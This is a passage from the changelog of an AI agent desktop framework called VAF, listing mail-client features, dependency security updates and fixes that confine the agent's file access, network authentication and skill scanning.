  what you typed. The window is wider now, with the message on the left and the
  Composer beside it on the right: a chat where you say what the reply should say,
  ask for changes ("shorter", "now more formal") and it refines what it just wrote,
  with Stop while it writes and an Undo that restores your text exactly. Draft and
  Rewrite sit in the footer next to Send. It puts a suggestion in the text field and stops there, so nothing is
  ever sent without you reading it and pressing Send, and it tells you how much of
  the conversation it actually read. It refuses to draft from a message flagged as
  possible phishing, and it can use what VAF remembers about you when you say what
  the reply should be about. New: a light-mode button in compose, so you can read
  the draft the way the recipient will. Admins can turn all of it off or change how
  much of a thread it reads (`mail_composer_*` settings). If the local model is not
  running yet, it is started for you instead of asking you to do it, with a note
  while it loads. Admins can additionally allow the Composer to quote older mail
  from other conversations (`mail_composer_mailbox_search_enabled`, off by default).
  The Composer knows what VAF remembers about you the same way the chat does, every
  time rather than only when you phrase a request a certain way, and it now writes a
  complete message (greeting, the point, a closing) in the language of the mail it is
  answering instead of a single bare sentence. It also tells apart which messages in
  a conversation you wrote and which the other person wrote, and writes in YOUR tone
  by following how you replied earlier in the same thread; if there is nothing of
  yours to go by it says so and stays neutral instead of inventing a style.
- The mail window's gear opens a built-in account panel: see your mail accounts,
  connect a new Gmail/Microsoft or IMAP account (with a Test button), reconnect,
  verify a connection, rename an account, toggle auto-sync, and remove an account.
  Removing an account that also powers your Calendar keeps it connected for
  Calendar.
- Library embedders can now set the agent's persona directly:
  `Agent(system_prompt="...")` replaces the on-disk "Soul" in the system prompt
  for that instance only, while the engine's technical instructions are kept.
  Previously the persona was a global on-disk file with no public API.
  Documented in EMBEDDING.md with a runnable example (examples/06_custom_persona.py).
- EMBEDDING.md now has a "Sub-agents as a library" section explaining that
  sub-agents run inline in a bare library process, while their windowed/async
  modes and the coder's sandbox need the full product's services.
- The skill scanner module gained a dependency-free content-hashing facility
  (SHA-2 and SHA-3): `hash_bytes` / `hash_text` and a deterministic,
  tamper-evident `hash_skill_folder` fingerprint, on a strong-only algorithm
  allow-list. Available for later integrity checks; not yet wired into the
  scan result.

### Changed
- The wording around mail image loading was corrected in the documentation. It
  protects the reader's browser identity (no cookies, referrer or browser
  fingerprint reach the sender) but it does NOT hide the reader's IP address, and
  it does not stop open-tracking: a tracking pixel's address is unique per
  recipient, so loading it still tells the sender the message was opened and when.
  Blocking images by default is the protection. `docs/integrations/EMAIL_CLIENT.md`
  now states both halves for privacy reviews.
- Server-side mailbox changes (read/unread, archive and delete replayed to the
  mail server) stay behind `mail_engine_write_enabled`, still off by default. Note
  that SENDING is deliberately NOT gated by it: a queued mail must be able to
  leave, so the agent's `reply_mail` and `forward_mail` verbs are live regardless
  (each still passes the high-risk send gate).
- Removed the dead Apple OAuth lane (provider entry, config keys
  `email_oauth_apple_client_id`/`_secret`, admin settings inputs and their
  locale strings, a dead sign-in URL branch in the setup wizard): Apple
  offers no OAuth mail API. iCloud Mail continues to connect via IMAP with
  an app-specific password, unchanged.

### Removed
- The `batch` tool is gone. It was listed as a Coder tool but could never be called: it was
  not registered for the main agent and not part of the Coder's tool set either. What it
  offered - running several tools at once - is what the agent already does in a single turn.
- The old mail dashboard and the separate email setup wizard are gone. Everything
  they did is in the mail window: reading mail, and the account panel behind its
  gear for connecting, reconnecting, testing, renaming, auto-sync and removing
  accounts (including the IMAP and SMTP server overrides the wizard offered, and
  the same hiding of sign-in buttons for providers an admin has not configured).
  The Overview security page reads its mail data from the new engine now.
- The old mail REST endpoints under `/api/email` are gone (message list, search,
  body, categories, category change, sender-rule backfill and the per-account
  sync). Mail is served from `/api/mail`. Sign-in and account management under
  `/api/email` are unchanged, because Calendar and the Connections page use them.
- The 30-minute background mail sync was removed. The mail engine's own sync
  (continuous, with push updates) is now the only one, so every mailbox was being
  fetched twice.
- The old mail transport (its own IMAP, Gmail API and Microsoft Graph paths for
  fetching, reading and sending) is gone; the mail engine handles all of it. An
  account that has not been connected for the engine can no longer send through the
  old path - it is refused with a message telling you to reconnect it, rather than
  failing quietly.
- The `mail_engine_v2_enabled` setting is gone. The mail engine is simply how mail
  works now, so there is nothing left to switch. `mail_engine_write_enabled` is
  unchanged and still off by default: it remains the separate switch for changes
  written back to the mail server (read/unread, archive, delete).
- Mail: with several accounts, only the first one kept its labels and "answered"
  markers when moving to the new mail engine. Every account now carries its own
  over, including labels belonging to mail that only arrives on a later sync, and
  it also happens when you sync manually rather than waiting for the background
  sync.
- Mail: adding an account with a password for an address that is already connected
  through sign-in is now refused with an explanation, instead of silently replacing
  the connection and disconnecting that account's calendar.
- The Logs page no longer dead-ends when debug logging is off. Three fixes
  from a live incident on a macOS install where a legacy config had
  `debug_logs_enabled: false`: the chain badge no longer claims "Chain
  intact" for an empty or missing timeline (an empty chain is vacuously
  intact; it now shows a neutral "No data yet" state), the timeline empty
  state is localized instead of hardcoded English, and the Debug Logs
  switch is back in Settings → Advanced - the empty states tell the user to
  enable it, so the switch has to exist in the UI.
- Corrected stale embedder docs: the FAQ said VAF was "not yet on PyPI" (it is,
  as a prerelease) and three docs claimed "no async API" despite the shipped
  `run_async`.

### Fixed
- **A tool the agent had just written for itself only worked after a restart.** When the
  agent creates a new tool, it is supposed to become usable straight away in the same
  conversation. The step that makes it live was never actually reached, so the tool was
  written correctly but stayed invisible until VAF was restarted next. It now appears
  immediately, as intended.
- **Mail did not work at all on some Windows and macOS installations.** The search index
  used a feature that needs a recent SQLite, and it was created together with the rest of
  the mail database - so on an older SQLite the whole mail store failed to be created, not
  just search. Affected setups running Python 3.10, which still ships an older SQLite on
  those two systems. The index now checks what the system supports and falls back to a form
  that works everywhere; searching, sorting by relevance and deleting behave the same, the
  index just takes a little more disk space there.
- **A workflow could open a skill somebody kept private.** Skills have a visibility setting,
  and in chat the agent respects it: a skill shared only with certain people stays closed to
  everyone else. A workflow step, however, was never told who had started it, so it acted as
  if an administrator were asking and could read any skill on the machine. Workflow steps now
  carry the identity of the person who started them. This closes the case for workflows you
  run from chat, for automations, and for a resumed workflow; saved workflows started from the
  library are covered by a broader fix still in progress.
- **The per-user tool and workflow selection said more than it does.** When creating or
  editing a user you can pick which tools and workflows they should have, and the wording read
  as though the choice were already in force. It is stored but not yet checked while the agent
  runs, so "Read-only" did not actually stop anything. The dialog now says so plainly instead
  of implying a restriction that is not there yet. The selection itself is unchanged and is
  kept for when it takes effect.
- **The "Add MCP server" dialog needed scrolling to reach its last field.** Test connection
  moved down next to Cancel and Save instead of occupying a row of its own, the empty band
  it left behind is gone, and the dialog is taller.
- **The failover setting looked navy in dark mode.** Its slider track and the step markers
  now use the same neutral tone as the other controls.
- **The agent could read files belonging to other people using the same VAF.** Writing was
  already confined to your own project folder, but reading was not, so the agent could open -
  or simply list - files in someone else's folder or elsewhere on the machine. Reading is now
  confined the same way. It is deliberately a little wider than writing: skills shared with
  you stay readable, because a skill may point the agent at its own reference files. A skill
  somebody kept private is not, which it previously was. Your own files, your uploads, and
  everything an administrator does are unaffected.
- **The local model stayed on your graphics card after switching to a cloud provider.** VAF
  already frees it in that situation, but two rules were holding it back for users who could
  never benefit from it. Background thinking asked to keep the model without checking that
  the next thinking run would run in the cloud and never touch it - and it asked that not
  only while a run was in progress but also while one was merely due, which stays true for as
  long as you are away. Separately, a setup with a local voice model reserved it whenever a
  VAF window was open, although a call loads what it needs when it starts. Roughly 3.4 GB now
  comes free on a provider switch. A call, a running task or a sub-agent still keeps the
  model; only the first call after an idle period waits briefly for it to load, which the
  call window already shows and handles.
- **Changing your API key only took effect after a restart.** Switching provider or key is
  handled in one place inside VAF, but the three parts that receive a settings change had
  each rebuilt that step by hand and each left pieces out. A key change with the provider
  unchanged was ignored entirely; VAF could keep telling the model, and the logs, that it
  was still the previous one; and if the new provider could not be reached, VAF could be
  left with no working model at all until you restarted, instead of simply staying on the
  one that was working. All three now go through the same implementation.
- **One of the agent's two ways to change a file skipped the per-user boundary.** When
  several people use one VAF, each is confined to their own project folder. Asking the
  agent to rewrite a file respected that; asking it to change a few lines in a file did
  not, so a file belonging to someone else could be altered, and a failed attempt even
  returned a few lines of that file. Both ways now enforce the same boundary. Nothing
  changes for a single-user VAF, for administrators, or for files of your own.
- **The agent could open VAF's own settings folder, where the keys live.** Asking the agent to
  read a file gave it access to the folder VAF stores itself in - the file holding every
  connected API key and the sign-in secret, saved copies of it, stored browser logins, voice
  profiles and every conversation. A key read out of there keeps working outside VAF and
  cannot be taken back, so the folder is now closed to the file tools for everyone, the owner
  of the machine included. Skills and workflows you create still live there and stay readable.
- **A second administrator was treated as an ordinary user by the file tools.** VAF lets you
  create more than one administrator, and they can do everything an administrator does -
  manage users, see every conversation, read the full settings. But when they asked the agent
  to work with a file, or opened a file from a chat, VAF checked only whether they were the
  very first administrator account and otherwise confined them to their own project folder.
  Administrators are now recognised as administrators everywhere. Nobody else gains access:
  ordinary users stay confined to their own files exactly as before.
- **A single device could lock everyone else out of signing in.** VAF blocks an address after
  repeated failed logins, but behind the built-in HTTPS proxy every device on the network
  counted as the same one. Five wrong passwords from anywhere blocked everybody for the next
  quarter of an hour, and the block could not be traced to whoever caused it. Attempts are now
  counted per device.
- **Conveniences meant for the computer VAF runs on reached the whole network.** Signing in at
  the machine itself gives a long-lived session, and an administrator there does not have to
  re-enter a two-factor code when the session refreshes - both because the person is physically
  at the keyboard. Behind the proxy every device on the network looked like the machine itself
  and received the same treatment. VAF now recognises which device is really the local one; the
  computer you run VAF on keeps both conveniences unchanged.
- **Your login history and the security log showed every device as the local computer.** Sessions
  and failed attempts from the network were recorded as coming from VAF's own machine, so it was
  impossible to see where a login had actually come from. Both now show the real device.
- **Devices on your network could reach VAF without logging in.** When network access was
  switched on, VAF's built-in HTTPS proxy passed every device to the backend as if it were
  the computer itself, so any device on the same network could open pages and APIs without
  a token, and even an expired or wrong token was let through. That included user
  management, the log viewer and the security dashboard. VAF now recognises which device a
  request really came from and asks anyone who is not on this computer to sign in.
  Signing in on another device, the desktop app, and first-time setup all keep working
  exactly as before. **After updating, restart VAF so the fix takes effect.**
- **A device on your network could pretend to be this computer.** The proxy added its own
  sender information alongside whatever a device had claimed, and the backend read the
  claimed value first. A device could therefore present itself as local and skip the check
  that ties a connected account (for example Gmail or a cloud drive) to the person who
  started the connection. The proxy now removes any claimed sender information before
  adding its own.
- Mail: an account the new mail engine does not sync yet (a Gmail or Microsoft
  account that has not completed the IMAP sign-in) is no longer reported as an
  empty mailbox. It stays visible in the mail client with a hint that it needs to
  be reconnected, instead of silently disappearing from the account list and
  reading as deleted.
- Mail: turning a per-account "Auto-sync" toggle off now actually stops that
  account from being polled by the new engine. It previously kept syncing (in fact
  more often than before), so the switch did the opposite of what it said.
- Mail: removing an account from Mail while keeping it connected for Calendar no
  longer resurrects itself - the background sync used to re-import the messages the
  removal had just deleted.
- Mail: Gmail's category tabs (Promotions, Social, Updates, Forums) are detected
  again. They are saved searches rather than labels, so reading them from the
  message labels never worked and every mail was filed as Primary; the category is
  now resolved through Gmail's own search over IMAP.
- Mail: a sender rule learned by relabelling a mail now also labels NEW mail from
  that sender. Previously the rule only re-labelled existing mail, so the promise
  that "future mail from this sender gets the same label" did not hold.
- Mail: connecting a Google account now grants everything the mail client needs in
  ONE sign-in. Previously a freshly connected account could not be used by the mail
  client at all and always needed a second, separate "Upgrade to IMAP" step. That
  separate step is gone: an older account that still needs it simply offers
  "Reconnect", the same sign-in as connecting. It preselects the account in
  question (so with several accounts the right one is reconnected), works in the
  standalone mail window, and the panel refreshes by itself once access is granted.
  Microsoft still needs a second sign-in for mail, because Microsoft issues mail and
  calendar access as two separate tokens that cannot be combined.
- Mail: accounts connected with a password or app password no longer show a
  permanent "IMAP not ready" warning - they speak IMAP by definition.
- Mail: opening a label or other non-inbox folder now fetches it on first open.
  Those folders sync on demand by design, but nothing ever requested them, so they
  stayed permanently empty.
- Mail: a message that could not be sent is no longer reported as sent. Such a
  message is held in the outbox and the mail client now shows a warning about it,
  with "Try again" and "Discard" so the warning can actually be cleared once the
  cause is fixed.
- Mail: the message list no longer keeps showing another folder's mail when a
  folder fails to load, and the list now names the folder it belongs to.
- Mail: the unread counts next to the folders update again. They were read once
  when the mail window opened and then never changed, so new mail, reading a
  message and syncing all left them stale.
- Mail: pressing Sync now reports when an account could not be synced, instead of
  spinning briefly and saying nothing.
- Mail: a new Gmail or Microsoft account can be connected straight from the mail
  window's account panel.
- Mail: three kinds of hidden tracker in HTML mail are now caught and reported.
  A CSS-escaped `url(`, `image-set(...)` and `src(...)` inside an inline style
  slipped past the filter with the third-party address intact, and the mail was
  shown as if nothing had been blocked. The browser's own rules stopped the actual
  request, so no address was ever contacted, but the warning was missing. Blocked
  styles are now counted, so the "external content blocked" notice is honest.
- Mail: image loading now uses the network proxy configured for the machine
  (`https_proxy`/`http_proxy`, honouring `no_proxy`). In managed networks that
  forbid direct internet access, loading images previously just failed, and the
  organisation could not see or filter what the mail view fetched.
- Testing or verifying a mail account no longer freezes the whole backend. The
  IMAP credential test/verify and OAuth token-exchange endpoints ran blocking
  network IO directly on the uvicorn event loop, so every other API request hung
  until the provider round-trip finished. All provider IO in the email routes now
  runs in worker threads.
- The Logs window no longer crashes with a blank "This page couldn't load"
  after a rebuild. A calendar-follow effect had been placed after the modal's
  early return, so the number of React hooks changed when the window opened
  (React error #310); the effect is back above the guard.
- A timed-out or stopped sandbox execution is now actually terminated inside
  the container. Slim sandbox images ship no pkill, so the old kill path
  silently did nothing: a timed-out package install kept running blind,
  finished after the workspace cleanup and left a 229MB orphan directory
  behind. The kill is also scoped to the single run's process tree, so it can
  never take down another user's concurrent sandbox execution in the shared
  container.
- The Logs window now follows the calendar: after midnight the audit chain,
  hero and activity panels advance to the new day as soon as it has events,
  instead of silently continuing to show yesterday (fresh tool runs appeared
  to be missing from the audit chain). Date handling also switched from UTC
  to local time, which had marked the previous day as "Today" until 02:00
  CEST - the same fix applies to the sidebar chain-alert probe. Explicitly
  picking an older day in the date selector still pins it.
- Running the test suite on a development machine no longer writes fake
  "Message sent via Discord" entries into the live Activity feed and channel
  history. A unit test executed the real send tool with only the network call
  mocked, so its bookkeeping side effects (activity notification, channel
  store row, outbound session stub for a placeholder recipient) landed in the
  real stores on every run - hundreds of entries had accumulated and looked
  like a compromise at first glance. No message ever left the machine; the
  test now isolates all side-effect stores and the debris has been removed.

### Security
- Whether an account counts as an administrator is now decided the same way everywhere.
  The check that lets administrators use restricted tools compared the stored role
  letter for letter, while the check that decides which files may be opened accepts the
  role regardless of capitalisation. An account whose role was stored as "Admin" would
  therefore have been given administrator access to files while still being refused
  restricted tools. Accounts created or edited in VAF always store the role in lower
  case, so this could not be triggered through the app; the two checks now share one
  rule regardless.
- Mail: a request carrying a user name but no user scope could be served from the
  local administrator's mailbox by the new mail engine (read and write). Such
  callers now stay on their own mail store, matching the isolation rule the other
  two layers already enforced.
- Outgoing email attachments now resolve their file paths under the same
  per-user filesystem jail that already protects librarian and file-write
  operations: in network mode a non-admin user's agent can no longer attach
  files outside that user's own data (previously only the static block list
  applied). The jail computation is now a single shared helper used by all
  three tools, with a regression test.
- The agent-side phishing-filter settings
  (`email_agent_phishing_filter_enabled`, `email_agent_phishing_score_threshold`,
  `email_agent_trusted_sender_domains`) and the IMAP/SMTP SSRF opt-out
  (`email_allow_private_hosts`) are now registered config keys and
  admin-write-only. Previously they were read with inline defaults and, in the
  SSRF case, any LAN user could have toggled the guard for the whole instance.
- Mail transport logs now mask account ids consistently (first 3 characters)
  and truncate provider error-response bodies; several error paths used to
  write the full account address and full API response into the always-on
  domain log.
- Dependency updates closing all 13 open Dependabot alerts: Next.js 16.2.9 to
  16.2.11 (nine advisories, incl. SSRF in Server Actions and in rewrites,
  middleware bypass with Turbopack, Server Action DoS and cache confusion),
  sharp 0.34.5 to 0.35.3 (inherited libvips CVEs, now forced via an override
  because Next.js still pins the vulnerable minor), brace-expansion 1.1.14 to
  1.1.16 (exponential-time expansion DoS, dev-only), DOMPurify 3.4.11 to
  3.4.12 (`CUSTOM_ELEMENT_HANDLING` bypass) and protobufjs 7.6.4 to 7.6.5 in
  the WhatsApp bridge (infinite loop in `.proto` option parsing).
- postcss is now forced to at least 8.5.12 via an override (arbitrary file
  read through attacker-controlled `sourceMappingURL`): Next.js exact-pins a
  vulnerable 8.4.31 copy, which the override dedupes away to a single
  patched node. Build-time tooling only, no runtime exposure.
- The session token that rides in the WebSocket handshake URL
  (`/ws?token=<jwt>`, unavoidable because WebSockets cannot send an
  Authorization header) is now masked to `token=***` in the server access log
  instead of being printed in full. A live, short-lived admin token could
  otherwise be replayed by anyone who read the terminal or the tray log. The
  same mask also covers `access_token` / `api_key` / `password` if they ever
  appear in a logged URL.

## [0.1.0a18] - 2026-07-23

### Security
- The ephemeral sandbox fallback (used when the persistent vaf-sandbox
  container is unavailable) now carries the same hardening as the persistent
  one: all Linux capabilities dropped, no-new-privileges, and its own isolated
  bridge network instead of Docker's default bridge - previously two
  concurrent ephemeral sandboxes (for example of two different users) could
  reach each other over the shared default bridge.
- Sandbox pip installs are now temporary and per-run: packages requested via
  the tool's packages parameter (and even in-code pip installs, redirected via
  PIP_TARGET) land in the run's private directory and are deleted with it, so
  nothing accumulates in the shared sandbox container across runs or users;
  package specs are validated before reaching the shell and the shared pip
  cache no longer grows.

### Fixed
- **The desktop window no longer navigation-loops between the dashboard and the
  login page.** With an expired auth cookie but a still-valid token in browser
  storage, the server-side route gate and the login page's "already logged in"
  check disagreed forever: the gate redirected to /login, the login page bounced
  back, and the window reloaded in a tight loop until the browser engine
  throttled navigation and the UI froze. The login page's bounce decision now
  uses the same authority as the server gate (the cookie only), stale
  browser-storage tokens are cleaned up, and a circuit breaker stops any future
  redirect ping-pong after two bounces instead of trapping the user. The root
  desync is also removed on the backend: the auth cookie's lifetime is now
  always derived from the token's own expiry instead of hardcoded 30-day
  values, so a cookie can never outlive the session it carries.
- **The Linux desktop window no longer stays dead after a GPU-driver crash.** Two
  incidents aborted the whole tray process from inside the host-side GPU
  compositing path (once inside the NVIDIA GL library while resizing the window),
  which the existing renderer-only crash recovery cannot catch. VAF now disables
  the NVIDIA driver's threaded optimizations for the tray process on NVIDIA hosts
  (GPU acceleration and vsync unaffected; export `__GL_THREADED_OPTIMIZATIONS`
  yourself to opt out), and the Linux shell launchers run the windowed tray under
  a bounded restart supervisor: an abnormal exit restarts the app within seconds
  (at most 3 times per 10 minutes), while a normal quit or Ctrl+C never does.

- **Chat no longer shows phantom date separators around invisible rows.** Live
  system-step notes are spliced into the message list with the current time;
  when one landed inside an older conversation, the day-separator logic compared
  against the invisible row and painted misordered "day ended / continued"
  pairs (e.g. July 21 / July 22 / July 22 / July 21) between two messages from
  the same day. Separators now only compare messages that actually render.

### Added
- **Installed skills are re-scanned periodically (post-install tamper
  detection).** The security scanner already checks every skill at create,
  update, upload and editor-save time (verified end-to-end against synthetic
  malicious skills); what it could not catch was a skill whose files change on
  disk AFTER installation. A background worker now re-scans all installed
  skills every `skills_rescan_interval_hours` (default 5, `0` disables),
  updates their persisted scan results, and raises a security event when a
  skill's risk level worsened. Blocked installs and admin overrides are
  recorded as security events too, so the Overview's skills panel shows real
  numbers: skills by risk level as a live donut, threats blocked today, admin
  overrides, re-scan alerts, the riskiest skills, and the time of the last
  full scan - an installed high-risk skill turns the protection banner red,
  a medium-risk one amber. A skill that re-scans as high-risk after install is
  automatically QUARANTINED: it disappears from every agent path (skill list,
  the read/list tools, the system prompt) until an admin resolves it on the
  dashboard - either delete it, or, if it is a false positive, restore it,
  which requires re-entering the admin's 2FA code so a stolen session alone
  cannot re-expose it to the agent. The protection banner now names the actual
  worst cause (e.g. "High-risk skill installed", "Channel in permissive mode")
  instead of always attributing a red state to the audit chain. Clicking a skill
  in the panel opens a detail view that re-scans it live and shows exactly WHY
  it was flagged (the matched rules with category, message and snippet) next to
  the resolution actions. A medium-risk skill can be acknowledged (2FA): it
  stays visible and still shown as medium, but the banner returns to green -
  the admin has reviewed and accepted it. When security events were recorded
  today (blocked access, rejected senders, skill blocks), the Log Files section
  shows a pulsing count that nudges the admin to open the security log, and the
  Logs button in the main sidebar shows an unread notification dot for new
  security events, so a blocked login or a quarantined skill is noticed without
  the window being open. Both the sidebar dot and the in-window log badge are
  unread-based against a shared marker: they clear once the admin opens the
  security log and re-light only on a newer event, rather than sticking as a
  permanent count.
- Logs Overview: the last three panels are now live. "Background agent" shows
  the proactive agent per user across all scopes (active run, the question it
  is waiting on with channel and nudge state, time since the last run with the
  tools it used, and the recent asked/replied/done/declined question history) -
  an admin oversight view served by a new admin-gated `GET /api/thinking/status`.
  "Recent supervised activity" lists the newest hash-chained tool actions of
  the selected day with per-user attribution, derived from already-loaded audit
  data. "Active supervised units" shows the live sub-agent watchdog (agent
  type, owner, runtime, heartbeat) with a stuck marker for stale units.
- Security: the supervisor watchdog endpoints are now caller-scoped. Previously
  any authenticated user could list ALL running sub-agent units (including
  other users' task text) and kill them by task id; now non-admins only see and
  cancel units of their own sessions, while the admin keeps the full attributed
  watchdog view.
- Fixed a test-isolation gap where a test suite wrote synthetic scope
  directories into the real thinking-requests store; the debris surfaced as
  phantom users in the new Background-agent panel and has been cleaned up.
- **Security event log: blocked access attempts are now recorded and visible.**
  Rejected connection attempts (non-LAN IPs, requests without or with invalid
  authentication, rejected WebSocket handshakes), failed login/2FA attempts,
  and unauthorized messenger senders (Telegram/WhatsApp/Discord messages
  dropped by the pairing gate, recorded with channel, sender id and time)
  are written to a new `security` log (visible in the Logs window's file rail)
  and to a structured store behind an admin-only API. Never logs passwords,
  codes, or tokens; a flood throttle keeps hammering attackers from growing the
  log unboundedly. In the Overview dashboard every protection module is now
  clickable: a detail popup shows the module's live data - for the firewall
  module the deflected attempts of the day (with counts for blocked requests
  and failed logins), the live-inspected Docker network isolation - every VAF
  container with its network and published ports, shown independent of LAN
  mode; a port bound beyond loopback (LAN-exposed) flips the module and the
  banner to the warning state - plus a button that jumps straight into the
  security log's history; for the code sandbox the live-inspected container hardening; for the
  audit chain the verification facts; for user isolation the enforcement mode
  (fail-closed in server mode), memory-DB reachability, and admin-level
  operational metrics: a live-measured RAG search latency (real pgvector
  distance query), the isolated per-user memory stores by username with their
  entry counts, the total memory-DB size, and the per-user folder totals (how
  many isolated folders each user owns and their summed disk usage, with
  legacy folders in an explicit unassigned bucket) - an unreachable memory
  database now shows as an amber warning on the dashboard instead of failing
  silently. The channel-perimeter module answers "is someone unauthorized
  talking to my bot?": per messenger it shows enabled state, ingress mode,
  paired-sender count, last activity and today's rejected count, with the
  rejected senders listed in the detail popup - and an enabled channel running
  in permissive mode turns the module and the banner amber. The audit-chain
  popup additionally breaks the day's secured events down per user, making
  visible that all users share one tamper-evident chain the admin verifies.
  The phishing-shield module shows how many synced messages are flagged and,
  per flagged mail, WHY: the matched heuristics (provider spam category,
  punycode sender domain, urgency/social-engineering language, executive
  impersonation via free-mail, phishing wording patterns) as readable chips
  with the score, plus a note that flagged mail is hidden from the agent's
  tools but never deleted. The guardrails module shows what actually governs
  the agent: the gate switches (plan gate, confirmation gate, incident gates,
  channel tool restrictions - with a visible warning when loosened), the live
  tool inventory grouped by permission level (read/write/dangerous/system,
  admin-only, channel-blocked), and - previously invisible anywhere - the
  standing permissions from the trust store: which tools carry a permanent
  "always allow" and which directories are trusted. With that, every
  protection module of the overview is wired to live data.
- **Logs window: new "Overview" tab (protection dashboard).** The Logs window now
  opens on an antivirus-style overview summarizing VAF's protection mechanisms:
  an overall protection-status banner, eight protection-module cards (audit
  hash-chain integrity, code sandbox, LAN firewall, user isolation, held actions,
  channel perimeter, phishing shield, guardrails/tool policy), an audit-chain
  panel, a skills-scanned/threats-blocked panel, a background-agent panel, and
  security-posture sections. The audit-integrity card, the audit-chain panel,
  and the overall status banner are wired live: chain verification verdict,
  events-secured count, the newest chain links (updating every 5 seconds while
  the tab is open), the last secured event, and a per-day selector. The status
  banner is a worst-of roll-up with four states (green "no anomalies", amber
  "attention", red "critical", grey "not measured") shown as a large shield
  motif filling the panel: it turns red the moment chain verification fails,
  amber on warning-level module states, and absent data renders as "not
  measured" instead of a false green. The code-sandbox module is wired live via
  a new admin-only status endpoint that inspects the real container: green
  while execution is container-enforced (running or on-demand), amber when the
  Docker daemon is unavailable (execution stays blocked, fail-closed) - the
  first warning input that can actually turn the banner amber. All remaining
  modules render an explicit
  "No data available" state; their bindings follow step by step.

## [0.1.0a17] - 2026-07-22

### Added
- **VAF is published to PyPI with every release.** Library users can install the
  framework with `pip install --pre vaf` (`--pre` is the recommended spelling while
  VAF is in alpha) and update it with `pip install -U --pre vaf`; the desktop/server installers
  keep working exactly as before. Publishing is tokenless (PyPI Trusted Publishing),
  and releases can be rehearsed against TestPyPI via a manual workflow first. The
  embedding guide gained a "Choosing a backend: local vs API" section, and the README
  now opens with a library quickstart.

### Changed
- **`vaf update` refuses to run outside a VAF source checkout.** On a pip-installed
  VAF (or a folder that is not a VAF source tree) the git self-updater now points to
  `pip install -U --pre vaf` instead of offering a git conversion that could have
  damaged the Python environment.
- **VAF's packaging moved to the modern Python standard (`pyproject.toml`).** The
  install commands do not change (`pip install -e .`, extras like `vaf[server]` and
  `vaf[all]` stay exactly the same), the license is now declared in the standard
  machine-readable form, and the `LICENSING.md` terms file ships inside the package.
- **Installing VAF with pip no longer runs platform setup scripts.** A plain
  `pip install -e .` used to silently trigger macOS/Windows provisioning scripts in
  some legacy flows; a pip install is now strictly a Python-package install. The
  desktop installers (`install.sh` / `install.ps1`) are unaffected and keep doing the
  full provisioning.
- **The `vaf` command now works on a minimal library install.** With only the base
  dependencies installed, `vaf --version`, `vaf prompt` and other light commands run
  normally, and commands that need optional components (for example `vaf run --web`
  or the Discord bridge) explain which extra to install (such as
  `pip install "vaf[server]"`) instead of crashing with an import error.

### Fixed
- **The document editor's page stays white in dark mode.** The DOCX editor's sheet is a
  rendering of real paper, and Print and PDF show exactly what is on screen, so it keeps its
  light appearance while the app around it goes dark.
- **A tool the local model tried to run no longer silently vanishes.** With the built-in
  local model, some tool calls (for example adding a calendar event) came out in a format the
  app recognised only for one specific model family. For every other local model the call was
  left as plain text in the chat and simply never ran, so nothing happened and no error was
  shown. That format is now recognised for any local model.
- **The app no longer runs its window on native Wayland, which could crash it on Linux.**
  VAF has always meant to run its window through XWayland (native Wayland conflicts with the
  browser engine and, with the GPU shared in-process, could freeze and then kill the app).
  That safeguard silently never applied on KDE and GNOME Wayland desktops, because those
  sessions set the display server themselves and VAF only filled in a value when none was
  set. It now sets it deliberately. If your system has no XWayland, VAF leaves your session
  alone instead of starting with no display at all, and `VAF_ALLOW_WAYLAND=1` keeps native
  Wayland if it works well for you. The choice is written to the startup log.
- **A slow or unreachable speech provider can no longer freeze the whole app.** The
  ElevenLabs voice/model catalog was fetched in a way that blocked the server's event loop,
  so opening Voice settings with a slow, unreachable or exhausted account could stall every
  request and the live connection for everyone until it timed out. It is now fetched without
  blocking, a failure is remembered briefly instead of being retried on every redraw, and two
  simultaneous requests share one lookup. The same blocking pattern was fixed in the email
  account verification and the Telegram dashboard.
- **The local model is no longer unloaded while it is still working.** When a longer task was
  running and you had not typed for a while, the app counted you as away and freed the model
  mid-task. The work then stalled behind failing retries and looked like a freeze, and two
  competing attempts to load the model again could collide. The app now keeps the model
  loaded whenever something is actually running, whether that is your message, a background
  helper or a live call. Loading is also serialized, so two parts of the app can no longer
  fight over it, a model that is merely still loading is waited for instead of killed, and
  stopped model processes are cleaned up instead of lingering.
- **A finished workflow is no longer labelled FAILED when it succeeded.** Workflows that run
  in their own process reported their outcome to the app, but the outcome itself was dropped
  on the way to the browser, so the panel fell back to showing a failure. Every step showed a
  green tick, the document was written, the chat said it worked, and the panel still said
  FAILED. The result now arrives intact, and so does the live output those runs stream.
- **The workflow panel no longer gets stuck showing a run that has long finished.** If the
  connection to the browser dropped while a workflow was running, everything that happened
  afterwards was lost, and the panel kept showing the last thing it had seen, with no way to
  close it. It now asks the app what the real state is when the connection returns, when you
  come back to the tab, and after a reload. If the run is over, the panel says so plainly and
  closes instead of inventing a result. It also has a close button now, which matters on
  phones where the panel covers the whole screen.
- **Terminal windows opened for background work now close again on Linux.** A window opened
  for a sub-agent or a workflow announced that it was closing and then stayed on a shell
  prompt forever, because a shell was started on top of the finished task. Windows now close
  when the work succeeded and stay open when it did not, so an error can still be read, and
  `--no-auto-close` keeps working as documented. On macOS this also depends on your Terminal
  profile setting for what happens when the shell exits.
- **No stray terminal window when the browser connection drops.** Work started from the app
  ran without a visible window only while a browser was connected. If the connection dropped
  during a long run, the next helper opened a terminal window on the desktop, and the app's
  Stop button could not reach it. The decision no longer depends on a browser being attached
  at that moment.
- **A busy workflow no longer floods and kills its own connection to the browser.** While a
  research step was running, its progress animation was forwarded to the browser frame by
  frame, hundreds of times per second. That was enough to drop the live connection in the
  middle of a run, after which the Workflow Runtime panel never advanced again and sat at
  the last state it had received. Progress output is now filtered and rate-limited before it
  is sent, in every place that forwards it, and the animation that produced it is no longer
  started when nobody is watching a real terminal. The separate workflow terminal keeps its
  colours and live display. Long, quiet steps are also no longer mistaken for stuck ones:
  the "no output" watchdog now allows a heavy step the time it is actually given.
- **A workflow that hands work to a background helper is no longer reported as crashed.**
  When a workflow step passes its work to a helper (writing a document, researching a
  topic), the workflow pauses and waits instead of finishing. Three of the places that read
  the result knew only "done" and "broken", so a perfectly healthy run was announced as
  failed while the work was still being produced, and the assistant apologized for a crash
  that never happened. A paused run is now recognized everywhere as still running, in chat,
  in the separate workflow terminal and in automation reports. Paused runs also remember
  which conversation they belong to, so switching conversations no longer discards them, and
  a run whose helper was the final step is now completed automatically in the app instead of
  only in the terminal client.
- **Telegram stays responsive while a voice message or file is transferred.** Sending or
  receiving audio, voice notes and documents held up the Telegram connection for as long as
  the transfer took, so other messages in the same chat had to wait behind it. Transfers now
